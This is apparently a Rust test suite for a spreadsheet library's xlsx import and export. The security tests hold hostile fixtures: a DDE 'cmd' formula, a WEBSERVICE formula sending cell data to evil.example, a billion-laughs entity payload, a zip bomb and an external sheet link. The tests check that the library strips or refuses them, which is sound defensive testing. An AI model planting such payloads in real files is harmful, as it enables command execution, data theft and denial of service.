use gridsmith_engine::addr::{parse_cell, parse_range};
use gridsmith_engine::*;
use gridsmith_xlsx::{export, import};
use std::io::{Cursor, Write};

fn set(b: &mut Book, sheet: u32, a: &str, v: &str) {
    let (r, c) = parse_cell(a).unwrap();
    b.apply(&Op::SetCells { sheet, cells: vec![(r, c, v.into())] }).unwrap();
}
fn get(b: &Book, sheet: u32, a: &str) -> String {
    let (r, c) = parse_cell(a).unwrap();
    b.text(sheet, r, c)
}
fn input(b: &Book, sheet: u32, a: &str) -> String {
    let (r, c) = parse_cell(a).unwrap();
    b.input(sheet, r, c)
}
fn rng(a: &str) -> Range {
    parse_range(a).unwrap()
}

/// Builds a package like the ones Excel writes.
struct Pkg(Vec<(String, String)>);

const NS: &str = r#"xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships""#;
const REL: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";

impl Pkg {
    fn new(sheet: &str) -> Self {
        let rels = |items: &str| format!(r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">{items}</Relationships>"#);
        Pkg(vec![
            ("_rels/.rels".into(), rels(&format!(r#"<Relationship Id="rId1" Type="{REL}/officeDocument" Target="xl/workbook.xml"/>"#))),
            ("xl/workbook.xml".into(), format!(r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><workbook {NS}><sheets><sheet name="Data" sheetId="1" r:id="rId1"/></sheets><definedNames><definedName name="Rate">Data!$B$1</definedName><definedName name="_xlnm.Print_Area" localSheetId="0">Data!$A$1</definedName></definedNames></workbook>"#)),
            ("xl/_rels/workbook.xml.rels".into(), rels(&format!(r#"<Relationship Id="rId1" Type="{REL}/worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="{REL}/styles" Target="styles.xml"/><Relationship Id="rId3" Type="{REL}/sharedStrings" Target="sharedStrings.xml"/>"#))),
            ("xl/worksheets/sheet1.xml".into(), format!("<worksheet {NS}>{sheet}</worksheet>")),
            ("xl/sharedStrings.xml".into(), format!(r#"<sst {NS}><si><t>Fish &amp; chips</t></si><si><r><t xml:space="preserve">Rich </t></r><r><rPr><b/></rPr><t>text</t></r><rPh sb="0" eb="1"><t>ignored</t></rPh></si><si><t>line_x000D_
two</t></si></sst>"#)),
            ("xl/styles.xml".into(), format!(r#"<styleSheet {NS}><numFmts count="1"><numFmt numFmtId="164" formatCode="&quot;€&quot;#,##0.00"/></numFmts><fonts><font><sz val="11"/><color theme="1"/><name val="Calibri"/></font><font><b/><sz val="14"/><color rgb="FFFF0000"/><name val="Arial"/></font></fonts><fills><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill><fill><patternFill patternType="solid"><fgColor theme="4" tint="0.5"/><bgColor indexed="64"/></patternFill></fill></fills><borders><border><left/><right/><top/><bottom/></border><border><left/><right/><top/><bottom style="medium"><color rgb="FF00FF00"/></bottom></border></borders><cellStyleXfs><xf numFmtId="0"/></cellStyleXfs><cellXfs><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/><xf numFmtId="14" fontId="0" fillId="0" borderId="0"/><xf numFmtId="164" fontId="1" fillId="2" borderId="1"><alignment horizontal="center" vertical="center" wrapText="1"/></xf></cellXfs><dxfs><dxf><font><b/></font></dxf></dxfs></styleSheet>"#)),
        ])
    }
    fn with(mut self, path: &str, body: &str) -> Self {
        self.0.retain(|(p, _)| p != path);
        self.0.push((path.into(), body.into()));
        self
    }
    fn bytes(&self) -> Vec<u8> {
        let mut z = zip::ZipWriter::new(Cursor::new(Vec::new()));
        for (p, b) in &self.0 {
            z.start_file(p.as_str(), zip::write::SimpleFileOptions::default()).unwrap();
            z.write_all(b.as_bytes()).unwrap();
        }
        z.finish().unwrap().into_inner()
    }
    fn open(&self) -> Result<(Book, gridsmith_xlsx::Report), String> {
        import(&self.bytes(), 0)
    }
    fn error(&self) -> String {
        self.open().err().expect("this file should be refused")
    }
}

#[test]
fn reads_what_excel_writes() {
    let sheet = r#"<sheetViews><sheetView workbookViewId="0"><pane ySplit="1" topLeftCell="A2" state="frozen"/></sheetView></sheetViews>
      <cols><col min="2" max="3" width="20" customWidth="1"/><col min="5" max="5" width="9" hidden="1"/></cols>
      <sheetData>
      <row r="1" ht="30" customHeight="1"><c r="A1" t="s"><v>0</v></c><c r="B1"><v>0.19</v></c><c r="C1" s="1"><v>45292</v></c><c r="D1" s="2"><v>1234.5</v></c></row>
      <row r="2"><c r="A2" t="s"><v>1</v></c><c r="B2"><f t="shared" ref="B2:B4" si="0">$B$1*C2</f><v>19</v></c><c r="C2"><v>100</v></c><c r="D2" t="b"><v>1</v></c></row>
      <row r="3"><c r="A3" t="s"><v>2</v></c><c r="B3"><f t="shared" si="0"/><v>38</v></c><c r="C3"><v>200</v></c><c r="D3" t="e"><v>#DIV/0!</v></c></row>
      <row r="4"><c r="A4" t="inlineStr"><is><t>inline</t></is></c><c r="B4"><f t="shared" si="0"/><v>57</v></c><c r="C4"><v>300</v></c><c r="D4" t="str"><f>A1&amp;"!"</f><v>Fish &amp; chips!</v></c></row>
      <row r="5"><c><f>SUM(C2:C4)*Rate</f><v>114</v></c><c><f>_xlfn.XLOOKUP(200,C2:C4,B2:B4)</f><v>38</v></c></row>
      </sheetData><mergeCells><mergeCell ref="F1:G2"/></mergeCells>"#;
    let (b, rep) = Pkg::new(sheet).open().unwrap();
    assert_eq!(b.state.sheets[0].name, "Data");
    assert_eq!(get(&b, 1, "A1"), "Fish & chips");
    assert_eq!(get(&b, 1, "A2"), "Rich text");
    assert_eq!(get(&b, 1, "A3"), "line\ntwo");
    assert_eq!(get(&b, 1, "A4"), "inline");
    assert_eq!(get(&b, 1, "C1"), "1/1/2024");
    assert_eq!(get(&b, 1, "D1"), "€1,234.50");
    assert_eq!((input(&b, 1, "B4"), get(&b, 1, "B4")), ("=$B$1*C4".into(), "57".into()));
    assert_eq!((get(&b, 1, "D2"), get(&b, 1, "D3")), ("TRUE".into(), "#DIV/0!".into()));
    assert_eq!((get(&b, 1, "A5"), input(&b, 1, "B5")), ("114".into(), "=XLOOKUP(200,C2:C4,B2:B4)".into()));
    let s = b.styles.get(b.state.sheets[0].get(0, 3).unwrap().style);
    assert!(s.bold && s.wrap && s.size == 14.0 && s.font == "Arial");
    assert_eq!((s.color.as_deref(), s.align.as_deref(), s.valign.as_deref()), (Some("#ff0000"), Some("center"), Some("middle")));
    assert_eq!(s.fill.as_deref(), Some("#a2b9e2"));
    assert_eq!(s.borders.bottom.as_ref().unwrap().style, "medium");
    let sh = &b.state.sheets[0];
    assert_eq!((sh.col_widths[&1], sh.col_widths[&4], sh.row_heights[&0]), (140.0, 0.0, 40.0));
    assert_eq!((sh.freeze_rows, sh.freeze_cols, sh.merges.clone()), (1, 0, vec![rng("F1:G2")]));
    assert_eq!((rep.formulas, rep.kept_total, rep.different_total), (6, 0, 0), "{rep:?}");
    assert!(rep.dropped.is_empty(), "{:?}", rep.dropped);
}

#[test]
fn reports_what_it_cannot_do() {
    let sheet = r#"<sheetData><row r="1"><c r="A1"><v>5</v></c><c r="B1"><f>OFFSET(A1,0,0)</f><v>5</v></c>
      <c r="C1"><f>[1]Other!A1</f><v>7</v></c><c r="D1"><f>A1*2</f><v>11</v></c><c r="E1"><f>B1+C1</f><v>12</v></c>
      <c r="F1"><f t="array" ref="F1:F2">A1:A2*2</f><v>10</v></c></row><row r="2"><c r="F2"><v>0</v></c></row></sheetData>
      <conditionalFormatting sqref="A1"/><dataValidations><dataValidation/></dataValidations>"#;
    let p = Pkg::new(sheet).with("xl/vbaProject.bin", "x").with("xl/charts/chart1.xml", "<c/>").with("xl/externalLinks/externalLink1.xml", "<x/>");
    let (b, rep) = p.open().unwrap();
    assert_eq!((get(&b, 1, "B1"), get(&b, 1, "C1"), get(&b, 1, "E1"), get(&b, 1, "F1")), ("5".into(), "7".into(), "12".into(), "10".into()));
    assert_eq!(rep.kept.iter().map(|k| k.cell.as_str()).collect::<Vec<_>>(), ["B1", "C1", "F1"]);
    assert_eq!(rep.kept[0].note, "OFFSET isn't supported yet");
    assert_eq!((rep.different_total, rep.different[0].note.as_str()), (1, "Excel: 11, here: 10"));
    for want in ["Macros", "Charts", "Links to other", "Conditional", "Data validation"] {
        assert!(rep.dropped.iter().any(|d| d.starts_with(want)), "{want}: {:?}", rep.dropped);
    }
}

#[test]
fn round_trip_keeps_everything_supported() {
    let mut b = Book::new();
    for (a, v) in [
        ("A1", "Item"), ("B1", "Price"), ("A2", "Käse 🧀"), ("B2", "$1,234.50"), ("A3", "'00123"), ("B3", "=B2*2"),
        ("C1", "2024-02-29"), ("C2", "12.5%"), ("C3", "TRUE"), ("D1", "=IF(A9=\"\",\"\",1)"), ("D2", "=1/0"),
        ("D3", "=SUM(IF(B2:B3>2000,B2:B3))"), ("D4", "=XLOOKUP(\"Item\",A1:A3,B1:B3)"), ("E1", "#N/A"), ("E2", "' padded "),
    ] {
        set(&mut b, 1, a, v);
    }
    let op = |b: &mut Book, j: &str| b.apply(&serde_json::from_str(j).unwrap()).unwrap();
    op(&mut b, r##"{"op":"set_style","sheet":1,"range":{"r0":0,"c0":0,"r1":0,"c1":1},"patch":{"bold":true,"fill":"#ddeeff","color":"#123456","align":"center","size":14}}"##);
    op(&mut b, r##"{"op":"set_style","sheet":1,"range":{"r0":0,"c0":7,"r1":1048575,"c1":7},"patch":{"italic":true,"num_fmt":"0.000"}}"##);
    op(&mut b, r##"{"op":"set_borders","sheet":1,"range":{"r0":0,"c0":0,"r1":2,"c1":1},"kind":"outside","border":{"style":"thin","color":"#000000"}}"##);
    b.apply(&Op::Merge { sheet: 1, range: rng("G5:H6") }).unwrap();
    b.apply(&Op::SetColWidth { sheet: 1, from: 0, to: 0, width: 150.0 }).unwrap();
    b.apply(&Op::SetRowHeight { sheet: 1, from: 4, to: 4, height: 40.0 }).unwrap();
    b.apply(&Op::Freeze { sheet: 1, rows: 1, cols: 1 }).unwrap();
    b.apply(&Op::AddSheet { name: Some("Second & last".into()), index: None }).unwrap();
    set(&mut b, 2, "A1", "=Sheet1!B3+1");

    let (bytes, replaced) = export(&b).unwrap();
    assert!(replaced.is_empty());
    let (c, rep) = import(&bytes, 0).unwrap();
    assert_eq!((rep.kept_total, rep.different_total), (0, 0), "{rep:?}");
    assert!(rep.dropped.is_empty(), "{:?}", rep.dropped);
    for (x, y) in b.state.sheets.iter().zip(&c.state.sheets) {
        assert_eq!(x.name, y.name);
        for (r, col, cell) in x.iter() {
            let at = addr::cell_name(r, col);
            assert_eq!(get(&b, x.id, &at), get(&c, y.id, &at), "{at}");
            assert_eq!(input(&b, x.id, &at), input(&c, y.id, &at), "{at}");
            assert_eq!(b.styles.get(cell.style), c.styles.get(y.style_at(r, col)), "{at}");
        }
        assert_eq!((&x.merges, x.freeze_rows, x.freeze_cols), (&y.merges, y.freeze_rows, y.freeze_cols));
    }
    let (x, y) = (&b.state.sheets[0], &c.state.sheets[0]);
    assert_eq!((x.col_widths[&0], x.row_heights[&4]), (y.col_widths[&0], y.row_heights[&4]));
    assert_eq!(b.styles.get(x.col_styles[&7]), c.styles.get(y.col_styles[&7]));
}

#[test]
fn dangerous_formulas_never_leave() {
    let sheet = r#"<sheetData><row r="1"><c r="A1"><f>cmd|'/c calc'!A1</f><v>1</v></c><c r="B1" t="str"><f>_xlfn.WEBSERVICE("http://evil.example/"&amp;C1)</f><v>x</v></c><c r="C1"><f>OFFSET(D1,0,0)</f><v>3</v></c></row></sheetData>"#;
    let (b, rep) = Pkg::new(sheet).open().unwrap();
    assert_eq!(rep.kept_total, 3);
    let (bytes, replaced) = export(&b).unwrap();
    assert_eq!(replaced, ["Data!A1", "Data!B1"]);
    let (c, _) = import(&bytes, 0).unwrap();
    assert_eq!((input(&c, 1, "A1"), input(&c, 1, "B1")), ("1".into(), "x".into()));
    assert_eq!((input(&c, 1, "C1"), get(&c, 1, "C1")), ("=OFFSET(D1,0,0)".into(), "3".into()));
}

#[test]
fn hostile_files_are_refused() {
    let ok = "<sheetData/>";
    let lol = r#"<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;">]><worksheet><sheetData/></worksheet>"#;
    assert!(Pkg::new(ok).with("xl/worksheets/sheet1.xml", lol).error().contains("document type"));
    assert!(import(b"not a zip", 0).err().unwrap().contains("doesn't look like"));
    assert!(import(&[0xD0, 0xCF, 0x11, 0xE0, 0], 0).err().unwrap().contains("password"));
    assert!(Pkg::new(ok).with("xl/worksheets/sheet1.xml", "<worksheet><sheetData><row").error().contains("damaged"));
    let deep = "<a>".repeat(5000);
    assert!(Pkg::new(ok).with("xl/worksheets/sheet1.xml", &deep).error().contains("damaged"));
    // About 600 MB of spaces that compress to under 1 MB.
    let bomb = Pkg::new(ok).with("xl/worksheets/sheet1.xml", &" ".repeat(600 << 20)).bytes();
    assert!(bomb.len() < 2 << 20);
    assert!(import(&bomb, 0).err().unwrap().contains("unusually large"));
    // External targets are ignored, so the sheet simply isn't found.
    let ext = format!(r#"<Relationships><Relationship Id="rId1" Type="{REL}/worksheet" Target="http://evil.example/s.xml" TargetMode="External"/></Relationships>"#);
    assert!(Pkg::new(ok).with("xl/_rels/workbook.xml.rels", &ext).error().contains("no worksheets"));
}

#[test]
fn damaged_files_never_crash() {
    let mut b = Book::new();
    set(&mut b, 1, "A1", "=SUM(B1:B3)");
    set(&mut b, 1, "B1", "text");
    let good = export(&b).unwrap().0;
    let mut x = 7u64;
    for _ in 0..3000 {
        let mut bad = good.clone();
        for _ in 0..4 {
            x = x.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
            let i = (x >> 20) as usize % bad.len();
            bad[i] = (x >> 50) as u8;
        }
        let _ = import(&bad, 0);
    }
    // Also scramble the XML itself, where checksums can't catch it.
    let sheet = r#"<cols><col min="1" max="2" width="9"/></cols><sheetData><row r="1" ht="5"><c r="A1" s="2" t="s"><f t="shared" si="0" ref="A1:B2">SUM(B1)</f><v>1</v></c></row></sheetData><mergeCells><mergeCell ref="A1:B2"/></mergeCells>"#;
    let bits = ["\"", "<", ">", "/", "-1", "99999999999", "&", "é", "NaN", "", "1e999", "&#0;", "$"];
    for _ in 0..3000 {
        x = x.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
        let i = (x >> 20) as usize % sheet.len();
        let s = format!("{}{}{}", &sheet[..i], bits[(x >> 45) as usize % bits.len()], &sheet[i + 1..]);
        let _ = Pkg::new(&s).open();
    }
}

#[test]
fn files_stay_neutral_with_german_settings() {
    let mut b = Book::new();
    let cells = vec![(0, 0, "1.5".into()), (0, 1, "=A1*2.5".into()), (0, 2, "=\"x\"&A1".into())];
    b.apply(&Op::SetCells { sheet: 1, cells }).unwrap();
    let us = gridsmith_xlsx::export(&b).unwrap().0;
    region::set(Region { decimal: ',', group: '.', day_first: true });
    b.apply(&Op::SetCells { sheet: 1, cells: vec![(0, 2, "=\"x\"&A1".into())] }).unwrap();
    let de = gridsmith_xlsx::export(&b).unwrap().0;
    assert_eq!(gridsmith_xlsx::csv::write(&b, 1).trim_start_matches('\u{feff}'), "1,5;3,75;x1,5\r\n");
    assert_eq!(gridsmith_xlsx::csv::read("1,5;2.000\r\n"), [(0, 0, "1.5".to_string()), (0, 1, "2,000".to_string())]);
    for bytes in [us, de] {
        let (back, report) = gridsmith_xlsx::import(&bytes, 0).unwrap();
        assert_eq!(back.input(1, 0, 1), "=A1*2.5");
        assert_eq!(back.text(1, 0, 1), "3,75");
        assert!(report.different.iter().all(|n| n.cell == "C1"), "{:?}", report.different);
    }
}
